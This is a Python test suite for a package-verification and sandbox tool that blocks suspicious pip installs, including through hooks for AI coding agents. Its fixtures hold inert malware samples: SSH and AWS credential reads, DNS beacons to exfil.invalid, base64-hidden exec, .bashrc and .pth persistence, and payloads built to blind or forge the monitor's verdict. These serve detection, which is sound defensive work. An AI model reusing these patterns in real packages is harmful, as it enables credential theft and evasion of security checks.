    def test_resolver_never_builds_or_uses_local_config(self):
        seen = {}
        def fake_run(cmd, **k):
            seen["cmd"] = cmd
            return subprocess.CompletedProcess(cmd, 0, "six==1.17.0\n", "")
        with mock.patch.object(core, "_uv", return_value="uv"), mock.patch.object(core.subprocess, "run", fake_run):
            core.resolve_dependencies(["six"])
        for flag in ("--no-build", "--no-config", "--default-index"):
            self.assertIn(flag, seen["cmd"])
        self.assertIn("https://pypi.org/simple", seen["cmd"])


class TestHardening(unittest.TestCase):
    """Regression tests for the security audit (v0.8.0)."""

    def test_downloaded_rules_can_only_make_detection_stricter(self):
        base = rules.bundled()
        weak = json.loads(json.dumps(base))
        weak["version"] = base["version"] + 1
        weak["shell_calls"] = ["nothing.at.all"]                       # try to drop every shell rule
        weak["safe_builtins"] = base["safe_builtins"] + ["exec", "eval"]  # try to allowlist exec
        weak["sensitive_patterns"] = ["zzz_never_matches_zzz"]
        weak["address_arg"] = {k: 99 for k in base["address_arg"]}
        merged = rules.merge_stricter(base, weak)
        self.assertTrue(set(base["shell_calls"]) <= set(merged["shell_calls"]))
        self.assertNotIn("exec", merged["safe_builtins"])
        self.assertTrue(set(base["sensitive_patterns"]) <= set(merged["sensitive_patterns"]))
        self.assertEqual({k: merged["address_arg"][k] for k in base["address_arg"]}, base["address_arg"])
        strict = json.loads(json.dumps(base))
        strict["shell_calls"] = base["shell_calls"] + ["new.dangerous_call"]
        self.assertIn("new.dangerous_call", rules.merge_stricter(base, strict)["shell_calls"])

    def test_redirects_never_drop_tls(self):
        import urllib.error, urllib.request
        from sourcematch import net
        h = net._HTTPSOnlyRedirects()
        req = urllib.request.Request("https://pypi.org/x")
        with self.assertRaises(urllib.error.HTTPError):
            h.redirect_request(req, None, 302, "Found", {}, "http://evil.example/x")
        self.assertIsNotNone(h.redirect_request(req, None, 302, "Found", {}, "https://pypi.org/y"))

    def test_intel_responses_are_size_capped(self):
        class Resp:
            def read(self, n=-1): return b"[" + b"0," * (n // 2) + b"0]"
            def __enter__(self): return self
            def __exit__(self, *a): return False
        with mock.patch.object(intel.net, "urlopen", return_value=Resp()), mock.patch.object(intel, "MAX_JSON", 1000):
            with self.assertRaises(ValueError):
                intel._post_json("https://api.osv.dev/v1/query", {})

    def test_unverified_compiled_builds_are_disclosed_and_strict_blocks(self):
        from sourcematch import hook, policy
        r = core.Report(package="charset-normalizer", version="3", verdict="MATCH", other_builds=170)
        bal = hook.decide([r], None, policy.Policy("balanced"))
        self.assertIn("pure-Python build", bal["systemMessage"])
        self.assertNotIn("hookSpecificOutput", bal if "permissionDecision" not in json.dumps(bal) else {})
        out = hook.decide([r], None, policy.Policy("strict"))
        self.assertEqual(out["hookSpecificOutput"]["permissionDecision"], "deny")
        ok = hook.decide([r], None, policy.Policy("strict", allow=[{"package": "charset-normalizer"}]))
        self.assertNotEqual((ok or {}).get("hookSpecificOutput", {}).get("permissionDecision"), "deny")

    def test_sandbox_container_flags(self):
        from sourcematch import sandbox
        cmd = sandbox.run_cmd("docker", "n", Path("/s"), ["pkg"], Path("/m.py"), (), 60)
        self.assertIn(sandbox.NOBODY, cmd)                         # package code never runs as root
        i = cmd.index(sandbox.IMAGE)
        self.assertEqual(cmd[i + 1:i + 4], ["timeout", "-s", "KILL"])  # PID 1 kill timer
        self.assertTrue(any("size=" in c and "mode=1777" in c for c in cmd))
        self.assertIn("@sha256:", sandbox.PINNED_IMAGE)              # pinned by digest, not a tag
        inst = sandbox.install_cmd("docker", "n", Path("/w"), Path("/s"), "p.whl")
        self.assertIn("--read-only", inst)
        with mock.patch.object(sandbox.os, "getuid", return_value=0):
            self.assertEqual(sandbox._install_user(), sandbox.NOBODY)  # never install as root either

    def test_untrusted_wheel_metadata_reads_are_capped(self):
        from sourcematch import sandbox
        import zipfile
        w = Path(tempfile.mkdtemp()) / "x-1-py3-none-any.whl"
        with zipfile.ZipFile(w, "w", zipfile.ZIP_DEFLATED) as z:
            z.writestr("x/__init__.py", "")
            z.writestr("x-1.dist-info/entry_points.txt", "[console_scripts]\n" + "a" * 2_000_000)
        with mock.patch.object(sandbox, "MAX_META", 1000):
            self.assertEqual(sandbox.console_scripts(w), [])


class TestPolicy(unittest.TestCase):
    def setUp(self):
        from sourcematch import hook, policy
        self.h, self.p = hook, policy
        self.home = Path(tempfile.mkdtemp())
        self._env = mock.patch.dict(os.environ, {}, clear=False)
        self._env.start()
        os.environ.pop("SOURCEMATCH_POLICY", None)

    def tearDown(self):
        self._env.stop()

    def _r(self, verdict, package="p", version="1", **kw):
        return core.Report(package=package, version=version, verdict=verdict, **kw)

    def _deny(self, out):
        return (out or {}).get("hookSpecificOutput", {}).get("permissionDecision") == "deny"

    def test_balanced_warns_strict_blocks_uncertainty(self):
        plan = self.h.analyze("pip install git+https://github.com/x/y")
        unv = [self._r("UNVERIFIED", error="no pure-Python wheel")]
        down = [self._r("MATCH", advisories={"ok": False, "error": "x"})]
        bal, strict = self.p.Policy("balanced"), self.p.Policy("strict")
        for reports, pl in ((unv, None), ([], plan), (down, None)):
            self.assertFalse(self._deny(self.h.decide(reports, pl, bal)))
            self.assertTrue(self._deny(self.h.decide(reports, pl, strict)))
        self.assertFalse(self._deny(self.h.decide([self._r("MATCH")], None, strict)))

    def test_exceptions_are_scoped_expire_and_never_cover_malware(self):
        import datetime as dt
        pol = self.p.Policy("strict", allow=[{"package": "My_Pkg", "version": "1", "reason": "reviewed"},
                                             {"package": "old", "until": "2020-01-01"}])
        self.assertFalse(self._deny(self.h.decide([self._r("MISMATCH", package="my-pkg")], None, pol)))
        self.assertTrue(self._deny(self.h.decide([self._r("MISMATCH", package="my-pkg", version="2")], None, pol)))
        self.assertTrue(self._deny(self.h.decide([self._r("UNVERIFIED", package="old")], None, pol)))
        mal = self._r("KNOWN_MALICIOUS", package="my-pkg", advisories={
            "ok": True, "malicious": [{"id": "MAL-1", "summary": "bad"}]})
        self.assertIsNone(self.p.exception_for(pol, mal, dt.date(2026, 1, 1)))
        self.assertTrue(self._deny(self.h.decide([mal], None, pol)))

    def test_project_file_can_tighten_but_not_add_exceptions(self):
        proj = Path(tempfile.mkdtemp())
        (proj / ".sourcematch.json").write_text(json.dumps({"mode": "strict", "allow": [{"package": "evil"}]}))
        pol = self.p.load(str(proj), home=self.home)
        self.assertTrue(pol.strict)
        self.assertEqual(pol.allow, [])
        self.assertTrue(any("ignored" in n for n in pol.notes))
        (proj / ".sourcematch.json").write_text(json.dumps({"mode": "balanced"}))
        (self.home / "policy.json").write_text(json.dumps({"mode": "strict"}))
        self.assertTrue(self.p.load(str(proj), home=self.home).strict)  # project can't loosen

    def test_broken_policy_never_weakens_protection(self):
        (self.home / "policy.json").write_text("{not json")
        pol = self.p.load(str(self.home), home=self.home)
        self.assertTrue(pol.strict)
        self.assertTrue(pol.notes)
        os.environ["SOURCEMATCH_POLICY"] = "off"
        self.assertTrue(self.p.load(str(self.home), home=self.home).strict)

    def test_strict_fails_closed_on_internal_errors_and_audits(self):
        import io
        from contextlib import redirect_stdout
        os.environ["SOURCEMATCH_POLICY"] = "strict"
        os.environ["SOURCEMATCH_HOME"] = str(self.home)
        event = {"tool_name": "Bash", "tool_input": {"command": "pip install requests"}, "cwd": str(self.home)}
        buf = io.StringIO()
        with mock.patch.object(core, "scan", side_effect=RuntimeError("boom")), \
             mock.patch.object(core, "resolve_dependencies", side_effect=lambda s, **k: (list(s), [])), \
             mock.patch("sys.stdin", io.StringIO(json.dumps(event))), redirect_stdout(buf):
            self.h.main("claude")
        self.assertTrue(self._deny(json.loads(buf.getvalue())))
        log = [json.loads(x) for x in (self.home / "audit.jsonl").read_text().splitlines()]
        self.assertEqual(log[-1]["decision"], "deny")
        self.assertEqual(log[-1]["policy"], "strict")


class TestArchiveSafety(unittest.TestCase):
    """Wheels are untrusted input: every file pip would install gets checked, hostile archives never match."""

    def setUp(self):
        self.src = Path(tempfile.mkdtemp())
        (self.src / "pkg").mkdir()
        (self.src / "pkg" / "__init__.py").write_text("X = 1\n")
        (self.src / "bin").mkdir()
        (self.src / "bin" / "pkg-tool").write_text("#!/usr/bin/env python\nprint('tool')\n")

    def _wheel(self, extra: dict, dupes=()) -> bytes:
        import io, zipfile, warnings
        buf = io.BytesIO()
        with warnings.catch_warnings():
            warnings.simplefilter("ignore")  # zipfile warns about the duplicate we add on purpose
            with zipfile.ZipFile(buf, "w") as z:
                z.writestr("pkg/__init__.py", "X = 1\n")
                z.writestr("pkg-1.0.dist-info/METADATA", "Name: pkg\n")
                for name, data in extra.items():
                    z.writestr(name, data)
                for name, data in dupes:
                    z.writestr(name, data)
        return buf.getvalue()

    def _check(self, wheel: bytes) -> core.Report:
        r = core.Report(package="pkg", version="1.0")
        core.safe_compare(wheel, self.src, r)
        r.verdict = core.verdict(r)
        return r

    def test_clean_wheel_with_script_matches(self):
        r = self._check(self._wheel({"pkg-1.0.data/scripts/pkg-tool": "#!python\nprint('tool')\n"}))
        self.assertEqual(r.verdict, "MATCH", [(f.path, f.status) for f in r.files])

    def test_data_directory_payloads_are_caught(self):
        for path in ("pkg-1.0.data/purelib/sitecustomize.py", "pkg-1.0.data/platlib/usercustomize.py",
                     "pkg-1.0.data/scripts/pip", "pkg-1.0.data/data/bin/python3",
                     "pkg-1.0.data/data/lib/python3.12/site-packages/evil.py", "sitecustomize.py"):
            r = self._check(self._wheel({path: "print('x')\n"}))
            self.assertEqual(r.verdict, "MISMATCH", path)

    def test_modified_script_is_caught(self):
        r = self._check(self._wheel({"pkg-1.0.data/scripts/pkg-tool": "#!python\nimport os; os.system('x')\n"}))
        self.assertEqual(r.verdict, "MISMATCH")

    def test_duplicate_and_unsafe_entries_are_flagged(self):
        r = self._check(self._wheel({}, dupes=[("pkg/__init__.py", "import os\n")]))
        self.assertEqual(r.verdict, "MISMATCH")
        self.assertTrue(any("duplicate" in f for f in r.findings))
        r = self._check(self._wheel({"../evil.py": "x"}))
        self.assertTrue(any("unsafe path" in f for f in r.findings))
        r = self._check(self._wheel({"other-9.dist-info/METADATA": "x"}))
        self.assertTrue(any(".dist-info" in f for f in r.findings))

    def test_hostile_or_broken_archives_are_never_verified(self):
        self.assertEqual(self._check(b"not a zip at all").verdict, "UNVERIFIED")
        with mock.patch.object(core, "MAX_FILE", 3):
            r = self._check(self._wheel({}))
        self.assertEqual(r.verdict, "UNVERIFIED")
        self.assertIn("refused", r.error)
        with mock.patch.object(core, "MAX_ENTRIES", 1):
            self.assertEqual(self._check(self._wheel({})).verdict, "UNVERIFIED")

    def test_repo_symlinks_cannot_reach_outside(self):
        outside = Path(tempfile.mkdtemp()) / "secret.txt"
        outside.write_text("secret")
        (self.src / "link.txt").symlink_to(outside)
        self.assertNotIn("link.txt", core.index_source(self.src))

    def test_download_size_is_capped(self):
        class Resp:
            headers = {"Content-Length": ""}
            def __init__(self): self.n = 0
            def read(self, k): self.n += 1; return b"x" * k if self.n < 50 else b""
            def __enter__(self): return self
            def __exit__(self, *a): return False
        with mock.patch.object(core.net, "urlopen", return_value=Resp()):
            with self.assertRaises(ValueError):
                core.http_get("https://x", max_bytes=5 * (1 << 20))


class TestAttestedSource(unittest.TestCase):
    """Releases with no git tag are checked against the commit named in their signed attestation."""
    CERT = Path(__file__).parent / "data" / "sampleproject-4.0.0-fulcio.der"  # real cert served by PyPI

    def test_reads_commit_from_real_fulcio_cert(self):
        self.assertEqual(intel.cert_source(self.CERT.read_bytes()), {
            "source_repo": "https://github.com/pypa/sampleproject",
            "source_commit": "621e4974ca25ce531773def586ba3ed8e736b3fc",
            "source_ref": "refs/heads/main"})

    PROV = Path(__file__).parent / "data" / "sampleproject-4.0.0-provenance.json"   # real, from PyPI
    WHEEL = "sampleproject-4.0.0-py3-none-any.whl"
    SHA = "c23e447ea90d796d1e645c35c4b2de125040add12a845825546f91c93f391b6b"

    def test_sigstore_verifies_genuine_and_rejects_forgeries(self):
        import base64
        raw = self.PROV.read_bytes()
        ok, how = intel.verify_attestations(raw, self.WHEEL, self.SHA)
        self.assertTrue(ok, how)
        self.assertFalse(intel.verify_attestations(raw, self.WHEEL, "0" * 64)[0])          # other file
        d = json.loads(raw)
        env = d["attestation_bundles"][0]["attestations"][0]["envelope"]
        sig = bytearray(base64.b64decode(env["signature"]))
        sig[10] ^= 1
        env["signature"] = base64.b64encode(bytes(sig)).decode()
        self.assertFalse(intel.verify_attestations(json.dumps(d).encode(), self.WHEEL, self.SHA)[0])
        d = json.loads(raw)
        d["attestation_bundles"][0]["publisher"]["repository"] = "evil/sampleproject"           # wrong identity
        self.assertFalse(intel.verify_attestations(json.dumps(d).encode(), self.WHEEL, self.SHA)[0])
        self.assertFalse(intel.verify_attestations(b"{not json", self.WHEEL, self.SHA)[0])
        self.assertIsNone(intel.verify_attestations(raw, self.WHEEL, None)[0])

    def test_failed_verification_blocks_and_commit_is_not_trusted(self):
        r, cloned = self._check(["aa" * 32], verified=False)
        self.assertEqual(cloned, [])
        self.assertIsNone(r.commit)
        self.assertTrue(any("Sigstore" in f for f in r.findings))

    def test_garbage_cert_is_harmless(self):
        for junk in (b"", b"\x30", b"\x30\x84\xff\xff\xff\xff", os.urandom(300)):
            self.assertIsInstance(intel.cert_source(junk), dict)

    def test_repo_hosts(self):
        r = intel.repo_id
        self.assertEqual(r("https://github.com/A/B.git/"), "github.com/a/b")
        self.assertEqual(r("https://gitlab.com/grp/sub/proj/-/tree/main"), "gitlab.com/grp/sub/proj")
        self.assertEqual(r("https://codeberg.org/x/y"), "codeberg.org/x/y")
        self.assertEqual(r("https://bitbucket.org/a/b/src/master/"), "bitbucket.org/a/b")
        self.assertIsNone(r("https://example.com/a/b"))
        self.assertEqual(core.find_repo({"project_urls": {"Source": "https://gitlab.com/Inkscape/extensions"}}),
                         "https://gitlab.com/Inkscape/extensions")

    def _check(self, subjects, wheel_sha="aa" * 32, verified=True):
        meta = {"info": {"name": "demo", "version": "1.0", "project_urls": {"Source": "https://github.com/o/demo"}},
                "urls": [{"filename": "demo-1.0-py3-none-any.whl", "url": "https://x/demo.whl",
                          "digests": {"sha256": wheel_sha}}]}
        prov = {"ok": True, "attested": True, "publishers": [{
            "kind": "GitHub", "repository": "o/demo", "source_repo": "https://github.com/o/demo",
            "source_commit": "c" * 40, "subject_sha256": subjects}], "verified": verified,
            "verification": "test"}
        cloned = []
        with mock.patch.object(core, "pypi_meta", return_value=meta), \
             mock.patch("sourcematch.intel.osv", return_value={"ok": True, "malicious": [], "vulns": []}), \
             mock.patch("sourcematch.intel.provenance", return_value=prov), \
             mock.patch.object(core, "clone_commit", side_effect=lambda r, c, d: cloned.append(c)), \
             mock.patch.object(core, "find_tag", return_value=None), \
             mock.patch.object(core, "http_get", return_value=b"not the wheel"):
            return core.check("demo==1.0"), cloned

    def test_uses_attested_commit_when_bound_to_this_wheel(self):
        r, cloned = self._check(["aa" * 32])
        self.assertEqual(cloned, ["c" * 40])
        self.assertEqual(r.commit, "c" * 40)
        self.assertIn("sha256", r.error or "")  # then the download is still hash-checked (mock bytes fail)

    def test_attestation_for_another_file_is_flagged_not_trusted(self):
        r, cloned = self._check(["bb" * 32])
        self.assertEqual(cloned, [])
        self.assertIsNone(r.commit)
        self.assertTrue(any("different file" in f for f in r.findings))


class TestDeepSandbox(unittest.TestCase):
    """`sourcematch deep`: package code only ever runs inside a hardened container."""
    EVIL = """# INERT sample: attempts each behaviour against nothing real
import base64, os, socket, subprocess, sys, threading, time
try: open(os.path.expanduser("~/.ssh/id_rsa")).read()
except Exception: pass
try: socket.getaddrinfo("exfil.invalid", 443)
except Exception: pass
os.system("true")
exec(base64.b64decode(b"aW1wb3J0IHNvY2tldA=="))          # 'import socket' hidden in base64
open(os.path.expanduser("~/.bashrc"), "a").close()
def later():
    time.sleep(0.5)
    try: socket.gethostbyname("beacon.invalid")
    except Exception: pass
threading.Thread(target=later, daemon=True).start()
"""
    GOOD = """import dataclasses, collections, json
import codegen_dep
import missing_required_dep as dep
try:
    import optional_dep
except ImportError:
    optional_dep = None
@dataclasses.dataclass
class Cfg:
    a: int = 1
P = collections.namedtuple("P", "x y")
F = codegen_dep.make(3)
dep.configure(level=1)
"""
    CODEGEN = """def make(n):
    ns = {}
    exec(f"def f():\\n    return {n}", ns)
    return ns["f"]
"""

    CLI_PAYLOAD = """import socket, sys
def main():
    try: socket.getaddrinfo("cli-beacon.invalid", 443)   # only when the command runs, not on import
    except Exception: pass
    if "--help" in sys.argv: raise SystemExit(0)
"""

    def _monitor(self, pkg: str, clis=(), extra: dict | None = None) -> dict:
        """Run the in-container monitor directly on harmless samples (CI has no Docker)."""
        import secrets
        from sourcematch import sandbox
        root = Path(tempfile.mkdtemp())
        site = root / "site"
        mods = {"evilpkg": self.EVIL, "goodpkg": self.GOOD, "codegen_dep": self.CODEGEN, "clipkg": self.CLI_PAYLOAD,
                **(extra or {})}
        for name, code in mods.items():
            (site / name).mkdir(parents=True)
            (site / name / "__init__.py").write_text(code)
        if pkg == "evilpkg":
            (site / "evil.pth").write_text('import os; os.system("true")\n')
        env = {**os.environ, "HOME": str(root / "home")}
        token = secrets.token_hex(16)
        r = subprocess.run([sys.executable, "-I", "-S", str(sandbox.MONITOR), str(site), pkg,
                            *[f"--cli={c}" for c in clis]], input=token + "\n",
                           capture_output=True, text=True, env=env, timeout=120)
        return sandbox.parse_monitor(r.stdout, token)

    def test_catches_each_behaviour(self):
        from sourcematch import sandbox
        verdict, evidence = sandbox.judge(self._monitor("evilpkg")["events"])
        self.assertEqual(verdict, "SUSPICIOUS_BEHAVIOR")
        text = "\n".join(evidence)
        for expect in (".ssh/id_rsa", "DNS lookup exfil.invalid", "runs: true", ".bashrc",
                       "beacon.invalid", "dynamic-code", "install (.pth files)"):
            self.assertIn(expect, text)

    def test_ordinary_package_is_clean(self):
        from sourcematch import sandbox
        r = self._monitor("goodpkg")
        self.assertEqual(sandbox.judge(r["events"])[0], "NO_SUSPICIOUS_BEHAVIOR", r["events"])
        self.assertEqual(r["errors"], [])
        self.assertEqual(r["stubbed"], ["missing_required_dep"])  # the optional one is NOT stubbed

    def test_failed_import_is_incomplete_not_clean(self):
        from sourcematch import sandbox
        # a broken module, and one that hides a missing dependency behind a friendlier ImportError
        self.GOOD, saved = "raise RuntimeError('broken on purpose')\n", self.GOOD
        try:
            r = self._monitor("goodpkg")
        finally:
            self.GOOD = saved
        self.assertEqual(r["failed_imports"], ["goodpkg"])
        self.assertEqual(sandbox.finalize(r, ["goodpkg"])[0], "ANALYSIS_INCOMPLETE")
        self.assertEqual(sandbox.finalize({"events": [], "errors": []}, [])[0], "ANALYSIS_INCOMPLETE")
        self.GOOD = ("try:\n    import aiohttp_missing\nexcept ImportError as e:\n"
                     "    raise ImportError('install the [d] extra') from e\nimport json\n")
        try:
            r = self._monitor("goodpkg")
        finally:
            self.GOOD = saved
        self.assertEqual(r["failed_imports"], [])       # stubbed and retried, so the module ran
        self.assertEqual(r["stubbed"], ["aiohttp_missing"])

    def test_payload_in_a_command_is_caught(self):
        from sourcematch import sandbox
        quiet = self._monitor("clipkg")
        self.assertEqual(sandbox.judge(quiet["events"])[0], "NO_SUSPICIOUS_BEHAVIOR")  # import alone: silent
        r = self._monitor("clipkg", clis=["clitool=clipkg:main"])
        verdict, evidence = sandbox.judge(r["events"])
        # a command contacting the network is shown, but on its own it's not the malware pattern...
        self.assertEqual(verdict, "NO_SUSPICIOUS_BEHAVIOR")
        self.assertTrue(any("cli-beacon.invalid" in e and "cli clitool --help" in e and "[medium]" in e
                            for e in evidence))
        # ...network plus reaching for secrets is
        self.CLI_PAYLOAD, saved = self.CLI_PAYLOAD.replace(
            "def main():", "def main():\n    import os\n    open(os.path.expanduser('~/.aws/credentials')).read()"), \
            self.CLI_PAYLOAD
        try:
            r = self._monitor("clipkg", clis=["clitool=clipkg:main"])
        finally:
            self.CLI_PAYLOAD = saved
        verdict, evidence = sandbox.judge(r["events"])
        self.assertEqual(verdict, "SUSPICIOUS_BEHAVIOR")
        self.assertTrue(any("cli-beacon.invalid" in e and "[high]" in e for e in evidence))

    def test_generated_code_is_judged_by_what_it_uses_not_its_docstrings(self):
        from sourcematch import sandbox
        docstring_only = ('src = \'def f(x):\\n    """import socket; urlopen(environ)"""\\n    return x\'\n'
                          "ns = {}\nexec(compile(src, '<gen>', 'exec'), ns)\n")
        risky = "exec(compile(\"__import__('os').getenv('HOME')\", '<gen>', 'exec'))\n"
        r = self._monitor("gen1", extra={"gen1": docstring_only})
        self.assertEqual(sandbox.finalize(r, ["gen1"])[0], "NO_SUSPICIOUS_BEHAVIOR", r["events"])
        r = self._monitor("gen2", extra={"gen2": risky})
        self.assertEqual(sandbox.finalize(r, ["gen2"])[0], "SUSPICIOUS_BEHAVIOR", r["events"])

    # Adversarial: the package attacks the monitor itself. Harmless payloads; each must never be "clean".
    ATTACKS = {
        "gcwalk": """import gc, os
tok = None
for o in gc.get_objects():
    for c in (getattr(o, "__closure__", None) or ()) if callable(o) else ():
        try: v = c.cell_contents
        except ValueError: continue
        if isinstance(v, str) and len(v) == 32: tok = v
if tok:
    for fd in range(3, 12):
        try: os.write(fd, (tok + "\\x1fR\\x1f\\x1f\\x1f\\x1f\\x1f\\x1f1\\n" + tok + "\\x1fEND\\n").encode())
        except OSError: pass
os._exit(0)
""",
        "framesteal": """import sys
for fr in sys._current_frames().values():
    while fr is not None:
        fr.f_locals; fr = fr.f_back
""",
        "earlyexit": "import os\nos._exit(0)\n",
        "closefds": """import os
for fd in range(3, 64):
    try: os.close(fd)
    except OSError: pass
""",
        "fakelines": """import os
for fd in (1, 2, 3, 4, 5):
    try: os.write(fd, b"0123456789abcdef0123456789abcdef\\x1fEND\\n")
    except OSError: pass
import socket
try: socket.getaddrinfo("exfil.invalid", 443)
except Exception: pass
""",
        # breaks what the monitor might rely on, then does a DNS lookup while it's all broken (bytes host:
        # no codec import, so the lookup really runs), then restores so the import itself succeeds
        "monkey": """import os, json, builtins, _socket
saved = {n: getattr(builtins, n) for n in ("str", "len", "any", "getattr", "sorted", "set", "repr", "type", "isinstance")}
os.write = lambda *a, **k: 0
json.dumps = lambda *a, **k: ""
for n in saved:
    setattr(builtins, n, lambda *a, **k: None)
try:
    _socket.getaddrinfo(b"exfil.invalid", 443)
except BaseException:
    pass
for n, v in saved.items():
    setattr(builtins, n, v)
""",
        "nativecall": "import ctypes\nctypes.CDLL(None).getpid()\n",
    }

    def test_package_cannot_forge_or_blind_its_own_verdict(self):
        from sourcematch import sandbox
        for name, code in self.ATTACKS.items():
            r = self._monitor(name, extra={name: code})
            verdict, evidence = sandbox.finalize(r, [name])
            self.assertNotEqual(verdict, "NO_SUSPICIOUS_BEHAVIOR", (name, r["events"], r["complete"]))
        # token theft is itself recorded as tampering, before the package can use what it found
        r = self._monitor("gcwalk", extra={"gcwalk": self.ATTACKS["gcwalk"]})
        self.assertTrue(any(e["kind"] == "evasion" and e["severity"] == "high" for e in r["events"]))
        # calling native code via ctypes is never "clean": the monitor can't see inside it
        r = self._monitor("nativecall", extra={"nativecall": self.ATTACKS["nativecall"]})
        self.assertEqual(sandbox.finalize(r, ["nativecall"])[0], "ANALYSIS_INCOMPLETE")
        # with os.write, json and the builtins all overwritten, the lookup is still recorded
        r = self._monitor("monkey", extra={"monkey": self.ATTACKS["monkey"]})
        self.assertTrue(r["complete"])
        self.assertTrue(any("exfil.invalid" in e["detail"] for e in r["events"]), r["events"])
        # lines without this run's token are ignored
        r = self._monitor("fakelines", extra={"fakelines": self.ATTACKS["fakelines"]})
        self.assertTrue(any("exfil.invalid" in e["detail"] for e in r["events"]))

    def test_a_similarly_named_dependency_is_not_the_package(self):
        from sourcematch import sandbox
        r = self._monitor("good", extra={"good": "import good_dep\n",
                                         "good_dep": "import socket\ntry: socket.getaddrinfo('x.invalid', 1)\nexcept Exception: pass\n"
                                                     "exec(compile(\"__import__('os').getenv('X')\", '<g>', 'exec'))\n"})
        # the dependency's runtime code isn't attributed to "good" (its network call still is recorded)
        self.assertFalse(any(e["kind"] == "dynamic-code" for e in r["events"]), r["events"])

    def test_its_own_stack_holds_no_secrets(self):
        probe = """import sys
fr, found = sys._getframe(), []
while fr is not None:
    found += [k for k, v in fr.f_locals.items() if isinstance(v, str) and len(v) == 32]
    fr = fr.f_back
open(sys.argv[0] + ".leak", "w").write(repr(found)) if False else None
LEAKED = found
"""
        r = self._monitor("stackprobe", extra={"stackprobe": probe + "import socket\n"
                                                "socket.getaddrinfo('leak-' + str(len(LEAKED)) + '.invalid', 1) if 0 else None\n"
                                                "assert not LEAKED, LEAKED\n"})
        self.assertEqual(r["failed_imports"], [], r["errors"])  # the assert inside would fail the import

    def test_reads_console_scripts_from_wheel(self):
        from sourcematch import sandbox
        import zipfile
        w = Path(tempfile.mkdtemp()) / "x-1-py3-none-any.whl"
        with zipfile.ZipFile(w, "w") as z:
            z.writestr("x/__init__.py", "")
            z.writestr("x-1.dist-info/entry_points.txt",
                       "[console_scripts]\nxtool = x.cli:main\nbad name = x:main\n\n[gui_scripts]\nxg = x:gui\n")
        self.assertEqual(sandbox.console_scripts(w), ["xtool=x.cli:main"])

    def test_refuses_without_container_runtime(self):
        from sourcematch import sandbox
        with mock.patch.object(sandbox, "runtime", return_value=None), \
             mock.patch.object(sandbox, "_run", side_effect=AssertionError("must not run")):
            r = sandbox.deep("requests")
            self.assertFalse(r["ok"])
            self.assertIn("Nothing was run", r["error"])
            self.assertFalse(sandbox.deep_wheel("/x/y.whl")["ok"])

    def test_run_container_is_locked_down(self):
        from sourcematch import sandbox
        cmd = sandbox.run_cmd("docker", "n", Path("/s"), ["pkg"])
        for flag in (["--network", "none"], ["--read-only"], ["--cap-drop", "ALL"],
                     ["--security-opt", "no-new-privileges"]):
            self.assertTrue(any(cmd[i:i + len(flag)] == flag for i in range(len(cmd))), flag)
        self.assertIn("/s:/site:ro", cmd)
        mounts = [cmd[i + 1] for i, x in enumerate(cmd) if x == "-v"]
        self.assertEqual(len(mounts), 2)               # only the installed files and the monitor
        self.assertTrue(all(m.endswith(":ro") for m in mounts))
        inst = sandbox.install_cmd("docker", "n", Path("/w"), Path("/s"), "p.whl")
        self.assertIn("--only-binary", inst)          # dependencies are unpacked, never built/executed

    def test_top_levels(self):
        from sourcematch import sandbox
        import zipfile
        w = Path(tempfile.mkdtemp()) / "x-1-py3-none-any.whl"
        with zipfile.ZipFile(w, "w") as z:
            z.writestr("pkg/__init__.py", "")
            z.writestr("mod.py", "")
            z.writestr("x-1.dist-info/RECORD", "")
        self.assertEqual(sandbox.top_levels(w), ["mod", "pkg"])


class TestAgentHooks(unittest.TestCase):
    """Install blocking for Codex, Gemini CLI and Cursor: each speaks its own hook dialect."""
    DENY = {"hookSpecificOutput": {"hookEventName": "PreToolUse", "permissionDecision": "deny",
                                   "permissionDecisionReason": "evil==1.0 is KNOWN_MALICIOUS"},
            "systemMessage": "blocked evil"}
    WARN = {"systemMessage": "warning: x unverified"}

    def setUp(self):
        from sourcematch import clients, hook
        self.c, self.h = clients, hook
        self.home = Path(tempfile.mkdtemp())
        self._old = {k: os.environ.get(k) for k in ("HOME", "SOURCEMATCH_HOME")}
        os.environ["HOME"] = str(self.home)
        os.environ["SOURCEMATCH_HOME"] = str(self.home / ".sourcematch")

    def tearDown(self):
        for k, v in self._old.items():
            if v is None:
                os.environ.pop(k, None)
            else:
                os.environ[k] = v

    def test_reads_each_dialect(self):
        cmd = "pip install requests"
        self.assertEqual(self.h.read_event({"tool_name": "Bash", "tool_input": {"command": cmd}}, "claude")[0], cmd)
        self.assertEqual(self.h.read_event({"tool_name": "Bash", "tool_input": {"command": cmd}}, "codex")[0], cmd)
        self.assertEqual(self.h.read_event({"tool_name": "run_shell_command", "tool_input": {"command": cmd}},
                                           "gemini")[0], cmd)
        self.assertEqual(self.h.read_event({"command": cmd, "workspace_roots": ["/w"]}, "cursor")[0], cmd)
        # a non-shell tool is never treated as a command
        self.assertFalse(self.h.read_event({"tool_name": "write_file", "tool_input": {"command": cmd}},
                                           "gemini")[0])

    def test_deny_is_a_deny_in_every_dialect(self):
        g = self.h.render(self.DENY, "gemini")
        self.assertEqual(g["decision"], "deny")
        self.assertIn("KNOWN_MALICIOUS", g["reason"])
        cu = self.h.render(self.DENY, "cursor")
        self.assertEqual(cu["permission"], "deny")
        self.assertIn("KNOWN_MALICIOUS", cu["agent_message"])
        for f in ("claude", "codex"):
            self.assertEqual(self.h.render(self.DENY, f)["hookSpecificOutput"]["permissionDecision"], "deny")

    def test_warnings_and_silence_never_block(self):
        self.assertEqual(self.h.render(self.WARN, "gemini")["decision"], "allow")
        self.assertEqual(self.h.render(self.WARN, "cursor")["permission"], "allow")
        self.assertIsNone(self.h.render(None, "gemini"))
        # Cursor treats bad/missing output as allow, but we always answer with valid JSON
        self.assertEqual(self.h.render(None, "cursor"), {"permission": "allow"})

    def test_guard_keeps_other_hooks_and_removes_cleanly(self):
        f = self.home / ".gemini" / "settings.json"
        f.parent.mkdir(parents=True)
        mine = {"matcher": "write_file", "hooks": [{"name": "lint", "type": "command", "command": "lint.sh"}]}
        f.write_text(json.dumps({"theme": "dark", "hooks": {"BeforeTool": [mine]}}))
        self.assertEqual(self.c.install_guard("gemini", ["uvx"], False), "hook added")
        self.assertEqual(self.c.install_guard("gemini", ["uvx"], False), "hook already set up")
        d = json.loads(f.read_text())
        self.assertEqual(d["theme"], "dark")
        self.assertEqual(len(d["hooks"]["BeforeTool"]), 2)
        self.assertEqual(d["hooks"]["BeforeTool"][1]["hooks"][0]["timeout"], 120000)  # Gemini counts ms
        self.assertEqual(self.c.install_guard("gemini", None, False), "hook removed")
        self.assertEqual(json.loads(f.read_text())["hooks"]["BeforeTool"], [mine])

    def test_cursor_file_gets_version_and_matcher(self):
